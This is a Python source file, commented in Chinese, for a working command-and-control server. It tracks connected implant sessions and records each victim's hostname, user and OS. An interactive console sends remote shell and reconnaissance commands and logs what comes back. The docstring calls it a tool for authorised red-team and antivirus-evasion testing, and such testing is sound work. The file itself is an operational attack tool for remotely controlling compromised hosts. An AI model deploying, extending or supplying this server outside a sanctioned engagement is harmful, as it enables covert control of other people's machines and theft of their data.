"""C2 服务端：多会话管理、心跳、命令下发、结果回收。

协议：自定义 JSON 行协议，基于 TCP。
  - 客户端 → 服务端：心跳 / 上线 / 命令结果
  - 服务端 → 客户端：命令队列

仅用于授权的红队演练与杀软对抗测试。
"""

from __future__ import annotations

import json
import socket
import threading
import time
import uuid
from typing import Dict, List, Optional


# ---------------------------------------------------------------------------
# 会话模型
# ---------------------------------------------------------------------------
class Session:
    def __init__(self, conn: socket.socket, addr: tuple):
        self.id = uuid.uuid4().hex[:8]
        self.conn = conn
        self.addr = addr
        self.hostname = ""
        self.username = ""
        self.os_info = ""
        self.last_seen = time.time()
        self.queue: List[dict] = []          # 待下发命令
        self.pending: Dict[str, dict] = {}   # 已下发待回传: cmd_id -> cmd
        self.alive = True

    def to_info(self) -> dict:
        return {
            "id": self.id,
            "addr": f"{self.addr[0]}:{self.addr[1]}",
            "hostname": self.hostname,
            "username": self.username,
            "os": self.os_info,
            "last_seen": int(time.time() - self.last_seen),
        }


class C2Server:
    def __init__(self, host: str = "0.0.0.0", port: int = 4444,
                 auth_key: str = "", verbose: bool = True):
        self.host = host
        self.port = port
        self.auth_key = auth_key          # 客户端上报的鉴权串（可空）
        self.verbose = verbose
        self.sessions: Dict[str, Session] = {}
        self._lock = threading.Lock()
        self._srv: Optional[socket.socket] = None
        self._running = False

    # ------------------------------------------------------------------
    def _log(self, msg: str):
        if self.verbose:
            print(f"[C2] {msg}")

    def _send(self, s: Session, obj: dict):
        try:
            s.conn.sendall((json.dumps(obj) + "\n").encode("utf-8"))
        except OSError:
            self._drop(s)

    def _recv_line(self, conn: socket.socket) -> Optional[dict]:
        buf = b""
        while b"\n" not in buf:
            chunk = conn.recv(4096)
            if not chunk:
                return None
            buf += chunk
            if len(buf) > 1 << 20:
                return None
        line = buf.split(b"\n", 1)[0]
        try:
            return json.loads(line.decode("utf-8"))
        except Exception:
            return None

    # ------------------------------------------------------------------
    def _handle(self, s: Session):
        """单个会话的主循环。"""
        while s.alive and self._running:
            msg = self._recv_line(s.conn)
            if msg is None:
                break
            self._dispatch(s, msg)
        self._drop(s)

    def _dispatch(self, s: Session, msg: dict):
        mtype = msg.get("type")
        s.last_seen = time.time()
        if mtype == "hello":
            s.hostname = msg.get("hostname", "")
            s.username = msg.get("username", "")
            s.os_info = msg.get("os", "")
            self._log(f"会话 {s.id} 上线: {s.username}@{s.hostname} ({s.addr[0]})")
            self._send(s, {"type": "ack", "session": s.id})
        elif mtype == "result":
            cmd_id = msg.get("cmd_id", "")
            if cmd_id in s.pending:
                cmd = s.pending.pop(cmd_id)
                self._log(f"会话 {s.id} 命令 {cmd_id} 结果:\n{msg.get('data', '')}")
                # 结果落盘
                self._save_result(s, cmd, msg.get("data", ""))
        elif mtype == "beat":
            # 心跳，无任务则回 noop
            pass

    def _save_result(self, s: Session, cmd: dict, data: str):
        try:
            with open("c2_results.log", "a", encoding="utf-8") as f:
                f.write(f"[{s.id}] cmd={cmd.get('cmd','')} -> {data}\n")
        except OSError:
            pass

    def _drop(self, s: Session):
        if not s.alive:
            return
        s.alive = False
        try:
            s.conn.close()
        except OSError:
            pass
        with self._lock:
            self.sessions.pop(s.id, None)
        self._log(f"会话 {s.id} 下线")

    # ------------------------------------------------------------------
    # 对外 API
    # ------------------------------------------------------------------
    def start(self):
        self._srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._srv.bind((self.host, self.port))
        self._srv.listen(64)
        self._running = True
        self._log(f"监听 {self.host}:{self.port}")
        while self._running:
            try:
                conn, addr = self._srv.accept()
            except OSError:
                break
            s = Session(conn, addr)
            with self._lock:
                self.sessions[s.id] = s
            self._log(f"新连接 {addr[0]}:{addr[1]} -> 会话 {s.id}")
            threading.Thread(target=self._handle, args=(s,), daemon=True).start()

    def stop(self):
        self._running = False
        if self._srv:
            try:
                self._srv.close()
            except OSError:
                pass
        for s in list(self.sessions.values()):
            self._drop(s)

    def send_command(self, session_id: str, cmd: str, args: str = "") -> Optional[str]:
        """给指定会话下发命令，返回 cmd_id。"""
        s = self.sessions.get(session_id)
        if not s or not s.alive:
            return None
        cmd_id = uuid.uuid4().hex[:8]
        payload = {"type": "cmd", "cmd_id": cmd_id, "cmd": cmd, "args": args}
        s.pending[cmd_id] = payload
        self._send(s, payload)
        return cmd_id

    def list_sessions(self) -> List[dict]:
        return [s.to_info() for s in self.sessions.values() if s.alive]


# ---------------------------------------------------------------------------
# 交互式控制台
# ---------------------------------------------------------------------------
COMMANDS = {
    "shell": "执行系统命令并回传结果",
    "whoami": "查看当前用户",
    "sysinfo": "系统信息",
    "upload": "上传文件（占位）",
    "download": "下载文件（占位）",
    "sleep": "设置心跳间隔",
    "exit": "退出服务端",
}


def interactive(server: C2Server):
    print("=" * 50)
    print("C2 控制台 —— 输入 help 查看命令")
    print("=" * 50)
    while True:
        try:
            line = input("c2> ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if not line:
            continue
        parts = line.split(maxsplit=2)
        op = parts[0].lower()
        if op == "help":
            for k, v in COMMANDS.items():
                print(f"  {k:<10} {v}")
            print(f"  {'sessions':<10} 列出在线会话")
            print(f"  {'use <id>':<10} 选中会话")
            print(f"  {'<cmd> <args>':<10} 对选中会话下发命令")
        elif op == "sessions":
            ss = server.list_sessions()
            if not ss:
                print("  无在线会话")
            for s in ss:
                print(f"  [{s['id']}] {s['username']}@{s['hostname']} "
                      f"{s['os']}  {s['addr']}  离线{s['last_seen']}s")
        elif op == "use":
            if len(parts) < 2:
                print("  用法: use <session_id>")
                continue
            sid = parts[1]
            if sid in server.sessions:
                global _cur_session
                _cur_session = sid
                print(f"  已选中会话 {sid}")
            else:
                print(f"  会话 {sid} 不存在")
        elif op == "exit":
            break
        else:
            if not globals().get("_cur_session"):
                print("  请先用 use <id> 选中会话")
                continue
            cmd_id = server.send_command(_cur_session, op,
                                         parts[1] if len(parts) > 1 else "")
            if cmd_id:
                print(f"  已下发命令 {cmd_id}")
            else:
                print("  会话已离线")


_cur_session = ""


if __name__ == "__main__":
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--key", default="", help="客户端鉴权串")
    args = ap.parse_args()
    server = C2Server(args.host, args.port, args.key)
    threading.Thread(target=server.start, daemon=True).start()
    interactive(server)
    server.stop()
